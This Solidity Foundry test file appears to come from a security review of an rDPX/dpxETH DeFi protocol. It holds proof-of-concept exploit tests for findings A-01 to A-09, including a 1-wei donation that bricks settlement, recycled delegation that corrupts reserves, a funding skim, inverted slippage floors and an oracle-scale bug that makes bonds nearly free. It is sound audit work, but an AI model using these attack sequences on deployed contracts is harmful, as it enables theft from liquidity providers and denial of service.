// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.19;

import "./BaseA.sol";
import { MockPairA, MockFactoryA, MockRouterA } from "./MocksA.sol";
import { UniV2LiquidityAMO } from "contracts/amo/UniV2LiquidityAmo.sol";
import { ReLPContract } from "contracts/reLP/ReLPContract.sol";

contract ReviewA is BaseA {
  // ------------------------------------------------------------------ A-01
  // control: without the donation, the admin settle of an ITM option works
  function test_A01_control_settleWorks() public {
    _bond(1 ether);
    rdpxOracle.updateRdpxPrice(1e7); // rDPX halves: strike (0.15) is ITM
    uint256[] memory ids = new uint256[](1);
    ids[0] = 0;
    core.settle(ids);
    assertEq(vault.totalActiveOptions(), 0);
  }

  /// claim A-01: 1 wei of WETH sent to the LP by anyone makes every settle revert
  function test_A01_oneWeiDonationBricksSettle() public {
    _bond(1 ether);
    rdpxOracle.updateRdpxPrice(1e7);
    uint256[] memory ids = new uint256[](1);
    ids[0] = 0;

    weth.mint(attacker, 1);
    vm.prank(attacker);
    weth.transfer(address(lp), 1);

    vm.expectRevert(bytes("Not enough collateral was sent out"));
    core.settle(ids);
    assertGt(vault.totalActiveOptions(), 0); // option stays open, LP loss/peg defence blocked
  }

  // ------------------------------------------------------------------ A-02
  /// claim A-02: addToDelegate + withdraw leaves totalWethDelegated inflated; sync() then understates the WETH
  /// reserve, or reverts outright once the phantom delegation exceeds the core's WETH balance.
  function test_A02_phantomDelegationUnderstatesReserve() public {
    _bond(10 ether);
    core.sync();
    uint256 honestReserve = _wethReserve();
    assertEq(honestReserve, weth.balanceOf(address(core)));

    weth.mint(attacker, 1 ether);
    vm.startPrank(attacker, attacker);
    weth.approve(address(core), type(uint256).max);
    uint256 id = core.addToDelegate(1 ether, 1e8);
    core.withdraw(id);
    vm.stopPrank();

    assertEq(weth.balanceOf(attacker), 1 ether); // attacker got everything back
    assertEq(core.totalWethDelegated(), 1 ether); // but the core still counts it
    core.sync();
    assertEq(_wethReserve(), honestReserve - 1 ether); // reserve understated by 1 WETH
  }

  function test_A02_phantomDelegationBricksSync() public {
    _bond(1 ether);
    uint256 coreWeth = weth.balanceOf(address(core));

    weth.mint(attacker, 1 ether);
    vm.startPrank(attacker, attacker);
    weth.approve(address(core), type(uint256).max);
    // the same 1 WETH, recycled
    for (uint256 i; i < 5; i++) {
      uint256 id = core.addToDelegate(1 ether, 1e8);
      core.withdraw(id);
    }
    vm.stopPrank();
    assertGt(core.totalWethDelegated(), coreWeth);
    assertEq(weth.balanceOf(attacker), 1 ether);

    vm.expectRevert(stdError.arithmeticError);
    core.sync();
  }

  // ------------------------------------------------------------------ A-03
  /// claim A-03: deposit() prices shares before updateFunding() books the accrued premium, so a depositor buys
  /// in at the stale price and redeems (after the update) at the higher one: a riskless skim of LP funding.
  function test_A03_depositBeforeFundingUpdateSkimsFunding() public {
    _bond(50 ether); // premium streams to LPs over the epoch
    vm.warp(block.timestamp + 3 days + 12 hours);

    uint256 dep = 100 ether;
    weth.mint(attacker, dep);
    vm.startPrank(attacker, attacker);
    weth.approve(address(lp), type(uint256).max);
    uint256 shares = lp.deposit(dep, attacker);
    (uint256 assets, ) = lp.redeem(shares, attacker, attacker);
    vm.stopPrank();

    emit log_named_uint("attacker profit (wei)", assets - dep);
    assertGt(assets, dep + 0.5 ether); // ~half of 1.46 WETH accrued funding taken in one tx
  }

  // ------------------------------------------------------------------ A-04
  function _twoOptionsThenCalcFunding() internal returns (uint256 strike) {
    _bond(1 ether);
    _bond(1 ether);
    (strike, , ) = vault.optionPositions(0);
    vm.warp(vault.genesis() + 1);
    uint256[] memory strikes = new uint256[](1);
    strikes[0] = strike;
    vm.prank(attacker, attacker); // permissionless
    vault.calculateFunding(strikes);
  }

  function test_A04_control_provideFundingWorks() public {
    _twoOptionsThenCalcFunding();
    core.provideFunding();
  }

  /// claim A-04: once calculateFunding() ran for the epoch, any settle() leaves totalActiveOptions below
  /// fundingPaymentsAccountedFor[epoch]; payFunding() then reverts (E6) for the rest of the epoch, so the live
  /// options are never paid for and LPs lose that epoch's premium.
  function test_A04_settleAfterCalculateFundingBlocksFunding() public {
    _twoOptionsThenCalcFunding();
    uint256 ptr = vault.latestFundingPaymentPointer();
    uint256 owed = vault.totalFundingForEpoch(ptr);
    assertGt(owed, 0);

    rdpxOracle.updateRdpxPrice(1e7);
    uint256[] memory ids = new uint256[](1);
    ids[0] = 0;
    core.settle(ids);
    rdpxOracle.updateRdpxPrice(2e7);

    assertGt(vault.totalActiveOptions(), 0); // option 1 is still live and owed funding
    vm.expectRevert(abi.encodeWithSelector(PerpetualAtlanticVault.PerpetualAtlanticVaultError.selector, 6));
    core.provideFunding();

    vm.warp(block.timestamp + 6 days); // still the same epoch
    vm.expectRevert(abi.encodeWithSelector(PerpetualAtlanticVault.PerpetualAtlanticVaultError.selector, 6));
    core.provideFunding();
  }

  // ------------------------------------------------------------------ A-05
  /// claim A-05: _curveSwap's fallback minOut uses the inverse price (dpxETH price for WETH->dpxETH and ETH price
  /// for dpxETH->WETH). Below peg the floor is ~0.9x instead of ~1.11x, so a swap that returns 18% less than fair
  /// value passes the "slippage" check.
  function test_A05_lowerDepegMinOutInverted() public {
    dpxOracle.updateDpxEthPrice(9e7); // 1 dpxETH = 0.9 ETH -> 1 WETH is worth 1.111 dpxETH
    curve.setBalances(100 ether, 300 ether);
    curve.setRate(0.91e18); // pool pushed by a sandwich: 1 WETH -> 0.91 dpxETH
    dpxETH.mint(address(curve), 100 ether);
    weth.mint(address(core), 20 ether);
    core.sync();

    uint256 out = core.lowerDepeg(0, 10 ether, 0, 0);
    uint256 fairMin = (10 ether * core.getEthPrice() / 1e8) * (1e8 - 5e5) / 1e8; // 0.5% below fair
    emit log_named_uint("minDy used", curve.lastMinDy());
    emit log_named_uint("fair min", fairMin);
    assertEq(out, 9.1 ether);
    assertLt(out, fairMin); // accepted although 18% below fair
    assertLt(curve.lastMinDy(), 9 ether);
  }

  function test_A05_upperDepegMinOutInverted() public {
    dpxOracle.updateDpxEthPrice(1.1e8); // 1 dpxETH = 1.1 ETH
    curve.setBalances(300 ether, 100 ether);
    curve.setRate(0.91e18); // 1 dpxETH -> 0.91 WETH
    weth.mint(address(curve), 100 ether);

    uint256 out = core.upperDepeg(10 ether, 0);
    uint256 fairMin = (10 ether * core.getDpxEthPrice() / 1e8) * (1e8 - 5e5) / 1e8;
    assertEq(out, 9.1 ether);
    assertLt(out, fairMin); // accepted although ~17% below fair
  }

  // ------------------------------------------------------------------ A-09
  /// claim A-09: the repo's own oracle (lib/rdpx-eth-oracle/src/RdpxEthOracle.sol:241-250) returns the rDPX
  /// price "in 1e18 decimals" (consult(token0, 1e18)); every consumer divides by 1e8. Same 0.2 WETH price, fed at
  /// the oracle's documented scale: the bond asks for 1e-10 of the rDPX it should.
  function test_A09_oracleScaleMismatchMakesRdpxLegFree() public {
    (uint256 rdpxAt1e8, ) = core.calculateBondCost(1 ether, 0);
    rdpxOracle.updateRdpxPrice(2e17); // 0.2 WETH in 1e18 decimals, as RdpxEthOracle.getRdpxPriceInEth returns
    (uint256 rdpxAt1e18, uint256 wethAt1e18) = core.calculateBondCost(1 ether, 0);
    emit log_named_uint("rDPX required, 1e8 feed", rdpxAt1e8);
    emit log_named_uint("rDPX required, 1e18 feed", rdpxAt1e18);
    assertLt(rdpxAt1e18 * 1e9, rdpxAt1e8); // > 1e9 times less rDPX

    uint256 rdpxBefore = rdpx.balanceOf(user);
    uint256 wethBefore = weth.balanceOf(user);
    uint256 rt = _bond(1 ether);
    assertGt(rt, 0); // bond issued
    assertLt(rdpxBefore - rdpx.balanceOf(user), 1e9); // paid < 1e-9 rDPX
    assertLe(wethBefore - weth.balanceOf(user), wethAt1e18);
  }

  // ------------------------------------------------------------------ A-06 / A-07 / A-08 helpers
  MockPairA pair;
  MockFactoryA fac;
  MockRouterA router;
  UniV2LiquidityAMO amo;

  function _amoSetup() internal {
    pair = new MockPairA(address(rdpx), address(weth));
    fac = new MockFactoryA(address(pair));
    router = new MockRouterA(pair);
    amo = new UniV2LiquidityAMO();
    amo.setAddresses(
      address(rdpx),
      address(weth),
      address(pair),
      address(core),
      address(rdpxOracle),
      address(fac),
      address(router)
    );
    // pool: 10000 rDPX / 2000 WETH (0.2 WETH per rDPX, same as the oracle)
    if (pair.token0() == address(rdpx)) pair.setReserves(10000 ether, 2000 ether);
    else pair.setReserves(2000 ether, 10000 ether);
    pair.mint(address(amo), 4000 ether);
    rdpx.mint(address(router), 10000 ether);
    weth.mint(address(router), 2000 ether);
  }

  /// claim A-06: reLP's swap floor multiplies WETH by the rDPX price instead of dividing; at 0.2 WETH/rDPX the
  /// floor is 25x below fair, so a sandwich that returns 5% of fair value still passes.
  function test_A06_reLPSwapFloorWrongDirection() public {
    _amoSetup();
    ReLPContract relp = new ReLPContract(); // deployer holds RDPXV2CORE_ROLE, standing in for the core
    relp.setAddresses(
      address(rdpx),
      address(weth),
      address(pair),
      address(core),
      address(reserve),
      address(amo),
      address(rdpxOracle),
      address(fac),
      address(router)
    );
    relp.setreLpFactor(9e4);
    amo.approveContractToSpend(address(pair), address(relp), type(uint256).max);

    router.setSwap(1, 4); // pushed pool: 1 WETH -> 0.25 rDPX (fair: 5 rDPX)
    relp.reLP(1 ether);

    uint256 minOut = router.lastSwapMinOut();
    emit log_named_uint("swap minOut", minOut);
    uint256 wethIn = router.lastSwapIn();
    uint256 fairOut = (wethIn * 1e8) / rdpxOracle.getRdpxPriceInEth(); // 5 rDPX per WETH
    emit log_named_uint("weth swapped", wethIn);
    emit log_named_uint("fair rDPX out", fairOut);
    emit log_named_uint("rDPX received", router.lastSwapOut());
    assertGt(minOut, 0);
    assertLt(minOut * 20, fairOut); // floor is < 5% of fair value
    assertLt(router.lastSwapOut() * 19, fairOut); // swap returned 5% of fair and was accepted
    assertGt(rdpx.balanceOf(address(core)), 0);
  }

  /// claim A-07: UniV2LiquidityAMO moves the core's tokens but never calls core.sync(); the core's reserve
  /// book keeps the pre-trade WETH figure.
  function test_A07_univ2AmoLeavesCoreReserveStale() public {
    _amoSetup();
    weth.mint(address(core), 100 ether);
    rdpx.mint(address(core), 500 ether);
    core.sync();
    core.approveContractToSpend(address(weth), address(amo), type(uint256).max);
    core.approveContractToSpend(address(rdpx), address(amo), type(uint256).max);
    uint256 booked = _wethReserve();

    router.setUseBps(9000);
    amo.addLiquidity(100 ether, 20 ether, 0, 0);

    assertEq(_wethReserve(), booked); // book unchanged
    assertEq(weth.balanceOf(address(core)), booked - 18 ether); // 18 WETH left the core
  }

  /// claim A-08: addLiquidity safeApproves the desired amount; a router that uses less (the normal case) leaves
  /// a non-zero allowance and every later addLiquidity reverts in safeApprove.
  function test_A08_univ2AmoAddLiquidityBricksAfterPartialUse() public {
    _amoSetup();
    weth.mint(address(core), 100 ether);
    rdpx.mint(address(core), 500 ether);
    core.sync();
    core.approveContractToSpend(address(weth), address(amo), type(uint256).max);
    core.approveContractToSpend(address(rdpx), address(amo), type(uint256).max);

    router.setUseBps(9000);
    amo.addLiquidity(100 ether, 20 ether, 0, 0);
    assertGt(rdpx.allowance(address(amo), address(router)), 0);

    vm.expectRevert(bytes("SafeERC20: approve from non-zero to non-zero allowance"));
    amo.addLiquidity(10 ether, 2 ether, 0, 0);
  }
}
